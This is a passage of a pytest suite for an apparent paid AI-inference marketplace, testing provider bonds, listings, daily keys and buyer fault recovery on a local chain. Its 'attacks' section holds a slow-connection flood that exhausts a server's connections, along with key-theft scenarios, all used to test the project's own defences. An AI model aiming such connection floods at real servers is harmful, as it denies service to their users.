    service._attestation_timestamps.clear()


def test_refusal_before_payment_costs_no_deposit(market: LocalMarket, honest: Provider) -> None:
    broken = market.provider((45_000, 8_000, 160_000, 160_000))
    assert broken.register() == 0
    real, calls = broken.service.get_quote, []

    def quote(*args: Any, **kwargs: Any) -> Any:
        calls.append(1)
        if len(calls) >= 2:
            raise ProviderError(HTTPStatus.SERVICE_UNAVAILABLE, "unavailable", "x")
        return real(*args, **kwargs)

    broken.service.get_quote = quote  # type: ignore[method-assign]
    client = market.buyer()
    result = client.chat(market.model, ASK, max_tokens=16)
    assert len(calls) >= 2 and result.provider_url != broken.url
    assert deposits(client) == [result.provider_url]
    broken.cli("exit", str(_id_of(market, broken.url)))


def test_chosen_provider_is_checked_against_its_listing(market: LocalMarket, honest: Provider) -> None:
    client, unlisted = market.buyer(), market.provider()
    with pytest.raises(ValueError, match="no market listing"):
        client.chat(market.model, ASK, max_tokens=16, provider_url=unlisted.url)
    with pytest.raises(client_module.ProviderNotFoundError, match="has not been checked"):
        client.ensure_channel(market.model, 1_000, provider_url=unlisted.url)
    assert deposits(client) == []
    assert client.chat(market.model, ASK, max_tokens=16, provider_url=honest.url).provider_url == honest.url


def test_restart_after_the_authorization_is_not_punished(
    market: LocalMarket, honest: Provider, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = market.buyer()

    def restarted(*_args: Any, **_kwargs: Any) -> Any:
        raise TLSPinMismatchError("new key")

    def other_meter(*_args: Any, **_kwargs: Any) -> Any:
        raise RuntimeError("provider attestation meter mismatch")

    url = client.chat(market.model, ASK, max_tokens=16).provider_url
    with monkeypatch.context() as patch:
        patch.setattr(client_module, "default_provider_infer", restarted)
        patch.setattr(client._wallet, "enroll_provider_tls_pin", other_meter)
        with pytest.raises(client_module.ProviderInferenceError):
            client.chat(market.model, ASK, max_tokens=16)
    _, failures, retry_at = client.registry.history.get(url)  # type: ignore[union-attr]
    assert failures == 1 and retry_at <= time.time()


# --- Operator commands -------------------------------------------------------------------------


def _state(market: LocalMarket, listing_id: int) -> Any:
    return market.contract.functions.get(listing_id).call()


def test_provider_life_cycle(market: LocalMarket, capsys: pytest.CaptureFixture[str]) -> None:
    """Every operator command, in the order in which an operator needs them."""
    item = market.provider((90_000, 10_000, 390_000, 390_000))
    usdc = market.usdc.functions
    start = usdc.balanceOf(item.account.address).call()
    assert market.cli("check", item.url, "--policy", str(market.policy_file)) == 0
    assert "buy one answer" in capsys.readouterr().out

    assert item.register(24_999_999) == 1
    assert "at least 25.00 USDC" in capsys.readouterr().err
    assert item.register() == 0
    listing = _id_of(market, item.url)
    assert f"register listing {listing}" in (out := capsys.readouterr().out) and "Paid until" in out
    assert item.register() == 1
    assert f"already listing {listing}" in capsys.readouterr().err

    assert item.cli("renew", str(listing)) == 0
    capsys.readouterr()
    assert item.cli("renew", str(listing)) == 1
    assert "already paid" in capsys.readouterr().err
    assert item.cli("prune", str(listing)) == 1
    assert "14 days after" in capsys.readouterr().err
    assert item.cli("withdraw", str(listing)) == 1
    assert "locked" in capsys.readouterr().err

    item.stop()
    item.rates = (95_000, 10_000, 395_000, 395_000)
    compose = market.template.replace(PROVIDER_SLOT, item.account.address).replace(
        RATES_SLOT, ",".join(map(str, item.rates))
    )
    old, item.machine = item.machine, SimulatedMachine(app_compose={**market.app_compose, "docker_compose_file": compose})
    old.close()
    unsigned = item.machine.quote
    item.machine.quote = lambda data: market.intel.sign(unsigned(data))  # type: ignore[method-assign]
    item.start()
    assert item.cli("update", str(listing), item.url, "--policy", str(market.policy_file)) == 0
    assert tuple(_state(market, listing)[5]) == item.rates

    assert item.cli("exit", str(listing)) == 0
    assert "can be withdrawn from" in capsys.readouterr().out
    assert market.cli("show", str(listing)) == 0
    assert "left the market" in capsys.readouterr().out
    assert item.cli("exit", str(listing)) == 1
    assert "left the market" in capsys.readouterr().err

    # Only this read-only call runs at the later time, so the shared chain clock does not move.
    unlock, bond = _state(market, listing)[2], _state(market, listing)[3]
    call = market.contract.functions.withdraw(listing, item.account.address)
    data = call.build_transaction({"from": item.account.address, "gas": 200_000, "gasPrice": 0, "nonce": 0})["data"]
    result = market.w3.provider.make_request(
        "eth_call",
        [
            {"from": item.account.address, "to": market.contract.address, "data": data},
            "latest",
            {},
            {"time": hex(unlock)},
        ],
    )
    assert "error" not in result, result
    assert bond == 100_000_000 and start - usdc.balanceOf(item.account.address).call() == bond + 2_000_000


def test_bond_is_raised_without_leaving(alone: LocalMarket, capsys: pytest.CaptureFixture[str]) -> None:
    item = alone.provider()
    assert item.register() == 0
    listing = str(_id_of(alone, item.url))
    paid_until = _state(alone, int(listing))[1]
    balance = alone.usdc.functions.balanceOf(item.account.address).call
    before = balance()
    capsys.readouterr()

    assert item.cli("raise", listing, "--bond", "250") == 0
    out = capsys.readouterr().out
    assert f"raise listing {listing}" in out and f"{item.account.address} is now 250.00 USDC" in out and "at most 1.50 USDC" in out
    assert "30 days cost 2.50 USDC" in out
    assert _state(alone, int(listing))[3] == 250_000_000 and _state(alone, int(listing))[1] == paid_until
    assert before - balance() == 151_500_000

    # Paid 60 days ahead, 45 of them left: the added 100 USDC cost one and a half periods.
    assert item.cli("renew", listing) == 0
    _later(alone, 15)
    before = balance()
    assert item.cli("raise", listing, "--bond", "350") == 0
    assert 101_499_000 < before - balance() <= 101_500_000
    capsys.readouterr()

    stranger, stranger_file = alone.wallet()
    for args, options, text in (
        (("raise", listing, "--bond", "350"), {}, "350.00 USDC already"),
        (("raise", listing, "--bond", "1"), {}, "must be higher"),
        (("raise", "999", "--bond", "1"), {}, "does not exist"),
        (("raise", listing, "--bond", "99000"), {}, "this costs"),
        (("raise", listing, "--bond", "360"), {"key_file": stranger_file}, f"{stranger.address} is not its daily key"),
    ):
        assert item.cli(*args, **options) == 1, args
        assert text in capsys.readouterr().err, args
    _later(alone, 20)
    assert item.cli("raise", listing, "--bond", "360") == 1
    assert "fee of 0.10 USDC covers 30 days, but only 24 full days" in capsys.readouterr().err
    before = balance()
    assert item.cli("raise", listing, "--bond", "360", "--pay-30-days") == 0
    assert before - balance() == 10_100_000
    _later(alone, 26)
    assert item.cli("raise", listing, "--bond", "370") == 1
    assert "`renew` it first" in capsys.readouterr().err
    assert item.cli("exit", listing) == 0
    capsys.readouterr()
    assert item.cli("raise", listing, "--bond", "370") == 1
    assert "left the market" in capsys.readouterr().err
    assert _state(alone, int(listing))[3] == 360_000_000


def test_renewal_by_a_stranger_during_a_raise_costs_nothing(
    alone: LocalMarket, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    item, stranger = alone.provider(), alone.provider(CHEAP)
    assert item.register() == 0
    listing = str(_id_of(alone, item.url))
    alone.send(item.account, alone.usdc.functions.approve(alone.contract.address, 2**255))
    before = alone.usdc.functions.balanceOf(item.account.address).call()
    real = market_module._send

    def renew_first(*args: Any, **options: Any) -> Any:
        monkeypatch.setattr(market_module, "_send", real)
        assert stranger.cli("renew", listing) == 0
        return real(*args, **options)

    monkeypatch.setattr(market_module, "_send", renew_first)
    assert item.cli("raise", listing, "--bond", "5000") == 1
    assert "somebody has just renewed" in capsys.readouterr().err
    assert alone.usdc.functions.balanceOf(item.account.address).call() == before


def test_spoiled_record_of_a_payee_is_forgotten_after_a_day(
    alone: LocalMarket, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A thief with the daily key points the listing at its own machine, which names the same payee and fails."""
    owner, rival = alone.provider(CHEAP), alone.provider()
    owner_address = owner.account.address
    daily, daily_file = alone.wallet()
    assert owner.register() == 0 and rival.register() == 0 and owner.cli("daily-key", daily.address) == 0
    listing, policy = str(_id_of(alone, owner.url)), ("--policy", str(alone.policy_file))
    evil = alone.provider(CHEAP, payee=owner_address)
    evil.machine.model_down = True
    assert owner.cli("update", listing, evil.url, *policy, key_file=daily_file) == 0
    client = alone.buyer()
    with pytest.raises(Exception):
        _ask(client, alone)
    assert owner.cli("daily-key", "none") == 0 and owner.cli("update", listing, owner.url, *policy) == 0

    def rank() -> int:
        return client.registry.check_url(alone.model, owner.url).priority

    assert rank() > 0
    now = time.time
    monkeypatch.setattr(market_module.time, "time", lambda: now() + 2 * 86_400)
    assert rank() == 0


def test_daily_key_works_but_cannot_take_money(alone: LocalMarket, capsys: pytest.CaptureFixture[str]) -> None:
    item = alone.provider()
    owner = item.account.address
    daily, daily_file = alone.wallet()
    policy = ("--policy", str(alone.policy_file))
    assert item.register() == 0
    listing = str(_id_of(alone, item.url))
    capsys.readouterr()

    def by_daily(*args: str) -> int:
        return item.cli(*args, key_file=daily_file)

    moved = item.url.replace("127.0.0.1", "localhost")
    assert by_daily("update", listing, moved, *policy) == 1
    assert "not its daily key" in capsys.readouterr().err
    for wrong, text in ((daily.address.lower(), "not a checksummed address"), (owner, "must be another one")):
        assert item.cli("daily-key", wrong) == 1
        assert text in capsys.readouterr().err
    assert item.cli("daily-key", daily.address) == 0
    assert f"{daily.address} may update and raise the listings of {owner}" in capsys.readouterr().out
    assert item.cli("daily-key", daily.address) == 0 and "Nothing to do" in capsys.readouterr().out
    assert alone.cli("show", listing) == 0 and f"daily key {daily.address}" in capsys.readouterr().out

    assert by_daily("update", listing, moved, *policy) == 0
    assert by_daily("raise", listing, "--bond", "200") == 1
    assert f"belong to {owner}; if that is right, add --owner {owner}" in capsys.readouterr().err
    assert by_daily("raise", listing, "--bond", "200", "--owner", daily.address) == 1
    assert by_daily("raise", listing, "--bond", "200", "--owner", owner) == 0
    assert by_daily("renew", listing) == 0
    state = Listing.from_chain(int(listing), _state(alone, int(listing)))
    assert (state.provider, state.bond, state.url) == (owner, 200_000_000, moved)
    alone.buyer().chat(alone.model, ASK, max_tokens=16)
    assert alone.settle(item).settled_count == 1
    earned = alone.channel.functions.credit(owner).call()
    assert earned > 0

    # A thief with the daily key.
    thief = alone.wallet()[0]
    capsys.readouterr()
    assert by_daily("exit", listing) == 1 and "does not own that listing" in capsys.readouterr().err
    assert by_daily("register", item.url, "--bond", "100", *policy) == 1
    assert "a daily key cannot" in capsys.readouterr().err
    assert by_daily("collect", "--contract", alone.channel.address, "--to", thief.address) == 0
    assert "Only the key of the payee can collect" in capsys.readouterr().out
    assert by_daily("daily-key", thief.address) == 0, "names a daily key of its own, which has no listings"
    assert alone.contract.functions.dailyKeyOf(owner).call() == daily.address
    assert alone.channel.functions.credit(owner).call() == earned

    # The owner replaces it, leaves, and gets everything.
    assert item.cli("daily-key", "none") == 0 and "no daily key any more" in capsys.readouterr().out
    assert by_daily("raise", listing, "--bond", "300") == 1
    assert "is not its daily key" in capsys.readouterr().err
    assert item.cli("exit", listing) == 0
    _later(alone, 7)
    assert by_daily("withdraw", listing, "--to", thief.address) == 1
    balance = alone.usdc.functions.balanceOf
    before = balance(owner).call()
    assert item.cli("withdraw", listing) == 0 and item.cli("collect", "--contract", alone.channel.address) == 0
    assert balance(owner).call() - before == 200_000_000 + earned


def test_update_refuses_a_listing_of_another_owner(alone: LocalMarket, capsys: pytest.CaptureFixture[str]) -> None:
    """One daily key can work for two owners. It must not point the listing of one at the machine of the other."""
    first, second = alone.provider(), alone.provider(CHEAP)
    daily, daily_file = alone.wallet()
    for item in (first, second):
        assert item.register() == 0 and item.cli("daily-key", daily.address) == 0
    listing = str(_id_of(alone, first.url))
    capsys.readouterr()
    assert first.cli("update", listing, second.url, "--policy", str(alone.policy_file), key_file=daily_file) == 1
    assert f"belongs to {first.account.address}" in capsys.readouterr().err


def test_commands_refuse_an_address_without_a_market(
    market: LocalMarket, honest: Provider, capsys: pytest.CaptureFixture[str]
) -> None:
    """A transaction to an empty address succeeds, so `exit` once said that it was done."""
    empty = market_module.Account.create().address
    for args in (("exit", "1"), ("prune", "1"), ("withdraw", "1")):
        command = ["market", *args, "--rpc-url", market.rpc_url, "--market", empty]
        assert _cli([*command, "--private-key-file", str(honest.key_file)]) == 1
        assert "no market contract" in capsys.readouterr().err
    with pytest.raises(ValueError, match="no market contract"):
        MarketRegistry(market.w3, empty, market.policy)


def _cli(args: list[str]) -> int:
    from timp import cli

    return cli.main(args)


def test_bond_is_not_sent_to_a_mistyped_address(
    market: LocalMarket, honest: Provider, capsys: pytest.CaptureFixture[str]
) -> None:
    good = "0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed"
    assert honest.cli("withdraw", "1", "--to", good[:-1] + "e") == 1
    assert "typing errors" in capsys.readouterr().err


def test_update_refuses_a_machine_with_another_model(
    market: LocalMarket, honest: Provider, capsys: pytest.CaptureFixture[str]
) -> None:
    contract = market.contract.functions
    call = contract.register(b"\x07" * 32, list(honest.rates), honest.url.encode(), 25_000_000)
    market.send(honest.account, market.usdc.functions.approve(market.contract.address, 2**255))
    other = contract.nextId().call()
    market.send(honest.account, call)
    assert honest.cli("update", str(other), honest.url, "--policy", str(market.policy_file)) == 1
    assert "another model" in capsys.readouterr().err
    assert honest.cli("exit", str(other)) == 0


def test_common_mistakes_get_a_sentence(
    market: LocalMarket, honest: Provider, capsys: pytest.CaptureFixture[str], tmp_path: Path
) -> None:
    policy = str(market.policy_file)
    empty = tmp_path / "empty.json"
    empty.write_text("{}")
    changed = market.provider(compose_edit=("TIMP_STRICT_SETTINGS", "TIMP_LOG_PROMPTS"))
    for args, text in (
        (("check", "https://127.0.0.1:1", "--policy", policy), "refused"),
        (("check", honest.url, "--policy", str(tmp_path / "none.json")), "No such file"),
        (("check", honest.url, "--policy", str(empty)), "it lacks chain_id"),
        (("check", changed.url, "--policy", policy), "TIMP_LOG_PROMPTS"),
        (("show", "999999"), "does not exist"),
    ):
        assert market.cli(*args) == 1, args
        assert text in capsys.readouterr().err, args
    poor = market.provider()
    market.send(poor.account, market.usdc.functions.transfer(market.owner, 10_000_000_000))
    assert poor.register() == 1
    assert "this costs 101.00 USDC" in capsys.readouterr().err
    before = ["--rpc-url", market.rpc_url, "--market", market.contract.address]
    assert _cli([*before, "market", "list", market.model]) == 0 and honest.url in capsys.readouterr().out
    assert _cli(["market", "check", honest.url]) == 1 and "TIMP_RPC_URL is required" in capsys.readouterr().err
    assert market.cli("list", "No/Such-Model") == 0
    assert "No current listings" in capsys.readouterr().err


# --- Attacks on a provider's server ------------------------------------------------------------


def _small_provider(market: LocalMarket) -> Provider:
    item = market.provider((97_000, 10_000, 397_000, 397_000))
    item.server.max_concurrent_requests = 8
    item.server._request_semaphore = threading.BoundedSemaphore(8)
    return item


def test_idle_connections_do_not_keep_buyers_out(market: LocalMarket) -> None:
    item = _small_provider(market)
    host, port = "127.0.0.1", item.port
    context = ssl._create_unverified_context()
    idle = []
    try:
        for _ in range(20):
            sock = context.wrap_socket(socket.create_connection((host, port), 5), server_hostname=host)
            sock.sendall(b"GET /v1/att")
            idle.append(sock)
        for _ in range(3):
            market.policy.check_machine(item.url, nonce_of(market))
    finally:
        for sock in idle:
            sock.close()


def test_full_server_never_drops_paid_work(market: LocalMarket) -> None:
    item = _small_provider(market)
    assert item.register() == 0
    client = market.buyer()
    entered, release, real = threading.Event(), threading.Event(), item.service.backend.generate_stream

    def slow(request: Any) -> Any:
        entered.set()
        release.wait(20)
        yield from real(request)

    answers: list[str] = []
    item.service.backend.generate_stream = slow  # type: ignore[method-assign]
    idle = []
    try:
        worker = threading.Thread(
            target=lambda: answers.append(
                client.chat(market.model, ASK, max_tokens=16, provider_url=item.url).content
            )
        )
        worker.start()
        assert entered.wait(20)
        for _ in range(30):
            try:
                idle.append(socket.create_connection(("127.0.0.1", item.port), 5))
            except OSError:  # Turned away, which is also fine.
                pass
        time.sleep(0.5)
        release.set()
        worker.join(20)
    finally:
        release.set()
        item.service.backend.generate_stream = real  # type: ignore[method-assign]
        for sock in idle:
            sock.close()
    assert len(answers) == 1
    item.cli("exit", str(_id_of(market, item.url)))


def test_errors_do_not_reveal_the_rpc_url(
    market: LocalMarket, honest: Provider, monkeypatch: pytest.MonkeyPatch
) -> None:
    def broken(*_args: Any, **_kwargs: Any) -> Any:
        raise OSError("Max retries exceeded with url: /v2/MYAPIKEY")

    client = market.buyer()
    monkeypatch.setattr(honest.service.verifier, "verify_channel", broken)
    with pytest.raises(Exception) as caught:
        client.chat(market.model, ASK, max_tokens=16, provider_url=honest.url)
    chain, texts = caught.value, []
    while chain is not None:
        texts.append(str(chain))
        chain = chain.__cause__  # type: ignore[assignment]
    assert "internal" in " ".join(texts) and "MYAPIKEY" not in " ".join(texts)


def test_incomplete_report_is_not_reused(market: LocalMarket, monkeypatch: pytest.MonkeyPatch) -> None:
    item = market.provider()
    with monkeypatch.context() as patch:
        patch.setattr(item.service.signer, "app_compose", lambda: None)
        with pytest.raises(ProviderError):
            item.service.get_attestation(nonce_of(market))
    item.service._shared_retry_at = 0
    assert item.service.get_attestation(nonce_of(market))["app_compose"]


def test_market_settings_in_the_environment_do_not_block_other_buyers(monkeypatch: pytest.MonkeyPatch) -> None:
    from timp import cli

    monkeypatch.setenv("TIMP_MARKET_ADDRESS", "0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed")
    monkeypatch.setenv("TIMP_BUYER_PRIVATE_KEY", "0x" + "11" * 32)
    monkeypatch.setenv("TIMP_DB_PATH", ":memory:")
    common = ["--rpc-url", "http://127.0.0.1:1", "--contract", "0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed"]
    args = cli.build_parser().parse_args([*common, "--providers", "https://provider.example", "models"])
    assert cli.build_config_from_args(args).market_address is None


def test_operator_mistakes_are_found_when_the_file_is_written() -> None:
    from render_compose import market_app_compose

    good = {"TIMP_PROVIDER_ADDRESS": "0x" + "ab" * 20, "TIMP_RATES": "1,2,3,4"}
    for change in ({"TIMP_RATES": "1, 2, 3, 4"}, {"TIMP_PROVIDER_ADDRESS": "ab" * 20}):
        with pytest.raises(ValueError, match="must be"):
            market_app_compose("", {**good, **change})


# --- Buyers recover from ordinary faults -------------------------------------------------------


@pytest.fixture
def alone() -> Iterator[LocalMarket]:
    """A market of its own, for tests in which one provider must be the only one."""
    with local_market() as running:
        yield running


def _ask(client: Any, market: LocalMarket) -> str:
    return client.chat(market.model, ASK, max_tokens=16).provider_url


def test_one_brief_fault_does_not_lose_the_only_provider(alone: LocalMarket) -> None:
    item = alone.provider()
    assert item.register() == 0
    client = alone.buyer()
    _ask(client, alone)
    item.machine.model_down = True
    with pytest.raises(client_module.ProviderInferenceError):
        _ask(client, alone)
    item.machine.model_down = False
    assert _ask(client, alone) == item.url

    # The buyer's own network is down during a background check, while the provider works.
    reg = client.registry
    real = reg.policy.check_machine

    def down(*_args: Any) -> Any:
        raise RuntimeError("network is unreachable")

    reg._searched[alone.model] = time.monotonic() - 301
    reg.policy.check_machine = down
    _ask(client, alone)
    reg._background[alone.model].join(60)
    reg.policy.check_machine = real
    assert _ask(client, alone) == item.url


def test_restart_during_parallel_requests_counts_once(alone: LocalMarket) -> None:
    item = alone.provider()
    assert item.register() == 0
    client = alone.buyer()
    _ask(client, alone)
    client.registry._searched.clear()
    item.stop()
    item.start()
    with ThreadPoolExecutor(4) as pool:
        for future in [pool.submit(_ask, client, alone) for _ in range(4)]:
            future.exception()
    assert _ask(client, alone) == item.url
    assert client.registry.history.get(item.url)[1] == 0


def test_restart_before_the_first_use(alone: LocalMarket) -> None:
    item = alone.provider()
    assert item.register() == 0
    client = alone.buyer()
    assert client.registry.select_providers(alone.model)
    item.stop()
    item.start()
    client.registry._searched.clear()
    assert _ask(client, alone) == item.url


def test_outage_at_intel_is_not_held_against_providers(alone: LocalMarket) -> None:
    item = alone.provider()
    assert item.register() == 0
    client, real = alone.buyer(), alone.intel.get_collateral_and_verify

    def down(*_args: Any) -> Any:
        raise ValueError("Failed to get collateral: error sending request for url")  # As the real library does.

    alone.intel.get_collateral_and_verify = down  # type: ignore[method-assign]
    with pytest.raises(client_module.ProviderNotFoundError):
        _ask(client, alone)
    alone.intel.get_collateral_and_verify = real  # type: ignore[method-assign]
    client.registry._searched.clear()
    assert _ask(client, alone) == item.url


def test_a_request_that_the_model_refuses_blames_nobody(market: LocalMarket, honest: Provider) -> None:
    from urllib.error import HTTPError
    import io

    client = market.buyer()
    url = _ask(client, market)
    item = next(p for p in market.providers if p.url == url)

    def refuse(*_args: Any, **_kwargs: Any) -> Any:
        raise HTTPError("http://model", 400, "Bad Request", {}, io.BytesIO(b"maximum context length"))  # type: ignore[arg-type]

    with pytest.MonkeyPatch.context() as patch:
        patch.setattr("timp.provider.urllib_request.urlopen", refuse)
        with pytest.raises(client_module.ProviderInferenceError, match="model_refused_request"):
            _ask(client, market)
    assert client.registry.history.get(item.url)[1] == 0
    before = deposits(client)
    with pytest.raises(ValueError):
        client.chat(market.model, [{"role": "user", "content": "a\ud800"}], max_tokens=16)
    assert deposits(client) == before


def test_paid_answer_survives_a_broken_history_file(market: LocalMarket, honest: Provider) -> None:
    client = market.buyer()
    _ask(client, market)
    client.registry.history._db.execute("DROP TABLE peers")
    assert client.chat(market.model, ASK, max_tokens=16).content


def test_corrupt_history_file_does_not_stop_the_client(market: LocalMarket, honest: Provider, tmp_path: Path) -> None:
    broken = tmp_path / "history"
    broken.write_bytes(b"garbage" * 500)
    reg = MarketRegistry(market.w3, market.contract.address, market.policy, history_path=str(broken))
    assert reg.select_providers(market.model)
    reg.close()


def test_second_name_does_not_clear_a_bad_record(market: LocalMarket, honest: Provider) -> None:
    bad = market.provider((40_000, 8_000, 150_000, 150_000))
    names = [bad.url, bad.url.replace("127.0.0.1", "localhost")]
    ids = [bad.list_directly(url, bad.rates) for url in names]
    bad.machine.model_down = True
    client, reg_answers = market.buyer(), []
    for _ in range(4):
        try:
            reg_answers.append(_ask(client, market))
        except client_module.ProviderInferenceError:
            reg_answers.append("failed")
        client.registry._searched[market.model] = time.monotonic() - 301
        client.registry.select_providers(market.model)
        client.registry._background[market.model].join(60)
    assert reg_answers.count("failed") == 1
    assert len([url for url in deposits(client) if url in names]) == 1
    for listing_id in ids:
        bad.cli("exit", str(listing_id))


def test_names_for_a_genuine_machine_are_not_contacted_in_every_search(
    offline: Any, market: LocalMarket, monkeypatch: pytest.MonkeyPatch
) -> None:
    listings = [
        Listing(i, "0x" + "11" * 20, 2**40, 0, 250_000_000, b"", (1, 1, 1, 1), f"https://f{i}.example") for i in range(2000)
    ]
    listings.append(Listing(9999, "0x" + "11" * 20, 2**40, 0, 25_000_000, b"", (1, 1, 1, 1), "https://honest.example"))
    monkeypatch.setattr(market_module, "read_listings", lambda *_a, **_k: list(listings))
    reg, contacted = registry(market), Counter()

    def check(url: str, *_args: Any) -> Any:
        contacted[url] += 1
        raise NotListedError("x")

    monkeypatch.setattr(reg, "_check", check)
    for _ in range(3):
        reg.search(market.model)
    assert contacted["https://honest.example"] == 1 and max(contacted.values()) == 1
    # A changed listing is contacted again at once.
    changed = Listing(9999, "0x" + "11" * 20, 2**40, 0, 25_000_000, b"", (2, 2, 2, 2), "https://honest.example")
    listings[-1] = changed
    reg.search(market.model)
    assert contacted["https://honest.example"] == 2


# --- Checks that no other test would miss ------------------------------------------------------


def test_expired_departed_and_small_listings_are_not_used(market: LocalMarket, honest: Provider) -> None:
    current = market_module.read_listings(market.w3, market.contract.address, market.model)
    assert any(item.url == honest.url for item in current)
    gone = market.provider()
    listing_id = gone.list_directly(gone.url, gone.rates)
    gone.cli("exit", str(listing_id))
    assert market_module.read_listings(market.w3, market.contract.address, market.model, [listing_id]) == []

    class Later:
        """The same chain, seen when every listing has expired."""

        def __init__(self) -> None:
            self.contract = market.w3.eth.contract

        def get_block(self, which: Any) -> Any:
            return {**market.w3.eth.get_block(which), "timestamp": 2**40}

    later = type("W3", (), {"eth": Later()})()
    assert market_module.read_listings(later, market.contract.address, market.model) == []
    strict = MarketPolicy({**market.policy_data, "min_bond": 100_000_001})
    assert registry(market, strict).search(market.model, [_id_of(market, honest.url)]) == []


def test_policy_can_accept_an_old_and_a_new_image(
    market: LocalMarket, honest: Provider, tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    old = market.policy_data["models"][market.model]
    new = {**old, "compose": old["compose"].replace("TIMP_STRICT_SETTINGS", "TIMP_NEW_SETTING")}
    file = tmp_path / "policy.json"

    def check(versions: Any) -> int:
        file.write_text(json.dumps({**market.policy_data, "models": {market.model: versions}}))
        return market.cli("check", honest.url, "--policy", str(file))

    for versions, text in ((old, "version 1 of 1"), ([new, old], "version 2 of 2"), ([old, new], "version 1 of 2")):
        assert check(versions) == 0
        assert text in capsys.readouterr().out
    assert check([new]) == 1
    assert "TIMP_NEW_SETTING" in capsys.readouterr().err
    assert check([]) == 1
    assert "no version" in capsys.readouterr().err
    bad = {**new, "app_compose": {**new["app_compose"], "key_provider": "kms"}}
    assert check([old, bad]) == 1, "every version must erase the disk"
    assert "key_provider" in capsys.readouterr().err
    both = MarketPolicy({**market.policy_data, "models": {market.model: [new, old]}})
    assert [e.url for e in registry(market, both).search(market.model)]


@pytest.mark.parametrize("register", ["mrtd", "rtmr0", "rtmr1", "rtmr2"])
def test_every_platform_register_is_checked(market: LocalMarket, honest: Provider, register: str) -> None:
    platform = {**market.policy_data["platforms"][0], register: "ab" * 48}
    policy = MarketPolicy({**market.policy_data, "platforms": [platform]})
    with pytest.raises(ValueError, match="platform is not approved"):
        policy.check_machine(honest.url, nonce_of(market))


def test_boot_log_holds_one_configuration() -> None:
    def replay(*names: str) -> str:
        register, events = bytes(48), []
        for name in names:
            event = hashlib.sha384(b"\x01\x00\x00\x08:" + name.encode() + b":" + b"\x01" * 32).digest()
            register = hashlib.sha384(register + event).digest()
            events.append({"imr": 3, "event": name, "event_payload": "01" * 32})
        return measured_compose_hash(events, register.hex())

    assert replay("compose-hash", "system-ready", "compose-hash") == "01" * 32
    with pytest.raises(ValueError, match="two compose-hash"):
        replay("compose-hash", "compose-hash", "system-ready")
    with pytest.raises(ValueError, match="no compose-hash"):
        replay("system-ready", "compose-hash")


# --- User stories, with the commands that a person types ----------------------------------------


def _buyer_args(market: LocalMarket, tmp_path: Path, key: str) -> list[str]:
    key_file = tmp_path / "buyer.key"
    key_file.write_text(key)
    return [
        "--rpc-url", market.rpc_url, "--contract", market.channel.address, "--private-key-file", str(key_file),
        "--db", str(tmp_path / "wallet.db"), "--confirmations", "1",
        "--market", market.contract.address, "--market-policy", str(market.policy_file),
    ]  # fmt: skip


def _new_key(market: LocalMarket) -> str:
    account = market_module.Account.create()
    market.fund(account.address)
    return account.key.hex()


def test_buyer_commands(
    market: LocalMarket, honest: Provider, tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    common = _buyer_args(market, tmp_path, _new_key(market))
    chat = [*common, "chat", "--model", market.model, "--max-tokens", "16"]
    assert _cli([*chat, "--json", "--provider", honest.url, "hello"]) == 0
    assert json.loads(capsys.readouterr().out)["provider_url"] == honest.url
    assert _cli([*chat, "hello"]) == 0 and "Simulated reply" in capsys.readouterr().out
    assert _cli([*common, "status"]) == 0


def test_chat_uses_the_provider_that_is_named(
    alone: LocalMarket, tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    cheap, dear = alone.provider(CHEAP), alone.provider()
    assert cheap.register() == 0 and dear.register() == 0
    chat = [*_buyer_args(alone, tmp_path, _new_key(alone)), "chat", "--model", alone.model, "--max-tokens", "16", "--json"]
    for options, expected in (((), cheap), (("--provider", dear.url), dear), (("--provider", cheap.url), cheap)):
        capsys.readouterr()
        assert _cli([*chat, *options, "hello"]) == 0
        assert json.loads(capsys.readouterr().out)["provider_url"] == expected.url


def _later(market: LocalMarket, days: float) -> None:
    market.w3.provider.make_request("evm_increaseTime", [int(days * 86_400)])
    market.w3.provider.make_request("evm_mine", [])


def test_owner_is_warned_before_the_fee_runs_out(alone: LocalMarket, capsys: pytest.CaptureFixture[str]) -> None:
    item, other = alone.provider(), alone.provider(CHEAP)
    owner = item.account.address
    mine = ("list", alone.model, "--owner", owner, "--warn-days", "5")
    assert alone.cli(*mine) == 1, "not listed at all"
    assert item.register() == 0 and other.register() == 0
    listing = str(_id_of(alone, item.url))
    capsys.readouterr()

    def shows(code: int, text: str) -> None:
        for command in (mine, ("show", listing, "--warn-days", "5")):
            assert alone.cli(*command) == code, command
            out = capsys.readouterr().out
            assert text in out and item.url in out and other.url not in out

    shows(0, "paid until")
    _later(alone, 24)
    shows(0, "5 days left")
    _later(alone, 1.5)
    shows(1, "4 days left")
    assert alone.cli("list", alone.model, "--owner", owner.lower()) == 0, "no warning without --warn-days"
    _later(alone, 6)
    capsys.readouterr()
    shows(1, "EXPIRED")
    assert alone.cli("show", listing) == 0
    assert "EXPIRED" in (out := capsys.readouterr().out) and "renew it to return" in out
    assert alone.cli("list", alone.model) == 0 and item.url not in capsys.readouterr().out
    assert item.cli("renew", listing) == 0
    capsys.readouterr()
    shows(0, "paid until")
    assert alone.cli("list", alone.model, "--warn-days", "5") == 1
    assert "needs --owner" in capsys.readouterr().err
    assert item.cli("exit", listing) == 0
    assert alone.cli(*mine) == 1 and alone.cli("show", listing, "--warn-days", "5") == 1


def test_owner_sees_all_listings_of_a_very_long_list(market: LocalMarket, monkeypatch: pytest.MonkeyPatch) -> None:
    owner = market.provider()
    for _ in range(3):
        owner.list_directly(owner.url)
    monkeypatch.setattr(market_module, "MAX_LISTINGS", 1)
    monkeypatch.setattr(market_module, "PAGE_SIZE", 1)
    every = market_module.read_listings(market.w3, market.contract.address, market.model, sample=False)
    assert sum(item.provider == owner.account.address for item in every) == 3
    assert len(market_module.read_listings(market.w3, market.contract.address, market.model)) <= 1
    for item in every:
        if item.provider == owner.account.address:
            owner.cli("exit", str(item.id))


def test_money_goes_to_the_named_address(alone: LocalMarket, capsys: pytest.CaptureFixture[str]) -> None:
    item = alone.provider()
    assert item.register() == 0
    charge = alone.buyer().chat(alone.model, ASK, max_tokens=16).charge_micro_usdc
